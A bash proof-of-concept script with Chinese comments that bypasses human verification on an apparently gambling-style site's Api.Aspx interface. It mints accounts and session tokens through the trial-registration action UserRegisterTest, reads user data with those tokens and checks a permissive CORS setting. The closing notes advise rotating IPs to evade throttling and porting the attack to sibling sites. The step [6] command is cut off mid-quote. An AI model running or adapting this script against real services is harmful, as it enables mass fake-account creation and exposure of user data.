# 娱乐 试玩注册接口 UserRegisterTest 绕过人机验证
# 前置：目标暴露 https://<HOST>//Api.Aspx 单入口 API；匿名；无需 Cookie/账号
# 依赖：curl（-k 容忍自签证书）；本靶标为 https://203.0.113.144:8126

HOST="${1:-https://203.0.113.144:8126}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36}"
REF="$HOST//"
SLP=3

echo "=== [0] 指纹：确认是 单入口 API ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST//Api.Aspx?ac=GetWebConfig" -o /dev/null -w 'HTTP %{http_code} len %{size_download}\n'
sleep $SLP

echo "=== [1] 阴性对照：正常注册被人机验证拦截 ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST//Api.Aspx?ac=UserRegister&UserName=zwtest&Pass=Abc12345"
echo
sleep $SLP

echo "=== [2] 阴性对照：发短信验证码同样被拦 ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST//Api.Aspx?ac=GetPhoneVerify&Phone=13800138000"
echo
sleep $SLP

echo "=== [3] 阴性对照：登录同样被拦 ==="
curl -k -s -A "$UA" -H "Referer: $REF" -X POST -H "Content-Type: application/x-www-form-urlencoded" \
 --data 'UserName=test&Pass=Wrong123' "$HOST//Api.Aspx?ac=UserLogin"
echo
sleep $SLP

echo "=== [4] 绕过：试玩注册接口，仅凭 pass 开号并签发 Cid ==="
PASS="Test$(date +%s)"
RESP=$(curl -k -s -A "$UA" -H "Referer: $REF" "$HOST//Api.Aspx?ac=UserRegisterTest&pass=$PASS")
echo "$RESP"
# 期望：{"Status":0,"LoginName":"Guset_<uid>","LoginPass":"<pass>","UserId":<uid>,"Cid":"<token>","Message":"恭喜您，注册成功!"}
CID=$(echo "$RESP" | sed -n 's/.*"Cid":"\([^"]*\)".*/\1/p')
echo "Cid = $CID"
sleep $SLP

echo "=== [5] 验令牌：Cid 走 query 才能进登录态 ==="
curl -k -s -A "$UA" -H "Referer: $REF" "$HOST//Api.Aspx?ac=GetUserInfo&Cid=$CID"
echo
sleep $SLP

echo "=== [6] 反证：Cid 放 Cookie 无效，回落游客 ==="
curl -k -s -A "$UA" -H "Referer: $REF" -H "Cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
echo

echo "=== [7] CORS 头（ACAO:* + ACAC:true）==="
curl -k -s -A "$UA" -D - -o /dev/null "$HOST//Api.Aspx?ac=GetWebConfig" | grep -i 'access-control'

# ==================== 复现要点 / 判据 ====================
# 判成立（三条同时满足）：
# a. UserRegister / GetPhoneVerify / UserLogin 均返回 {"Status":5,"Message":"请先完成人机验证!"}
# b. UserRegisterTest&pass=xxx 返回 Status:0 且带 Cid
# c. 用该 Cid 调 GetUserInfo 能拿回同一 UserId 的完整资料（Balance 等）
# 失败常见原因：
# - Status:5「请先完成人机验证!」→ 该试玩分支已被修复/挂上验证码，本条不成立
# - Status:1「您的操作过于频繁」→ 单 IP 节流命中，换出口 IP 或等窗口再试，不是失效
# - Cid 拿回 UserId:0 → 令牌无效或已过期；确认 Cid 是用 query 传的，不是 Cookie
# - 400/404/整页 HTML → action 名不对或 target 不是这套 前端，先跑 [0] 指纹
# 附带面：
# - 响应体回显明文密码 LoginPass + Cid（16位）+ UserId 自增 ⇒ 用户总量可推算
# - Cid 仅 URL query 传递 ⇒ 易被 Referer / 访问日志 / 代理日志抓取
# - API 全站 CORS access-control-allow-origin:* 且 allow-credentials:true ⇒ 任意站点可跨域带令牌读数据
#
# 同类站迁移：action 名大小写不敏感（ac=userregistertest 亦可试）；同一族前端多挂
# /vn/、/xy/、// 等子路径，逐个换前缀跑 [4] 即可。
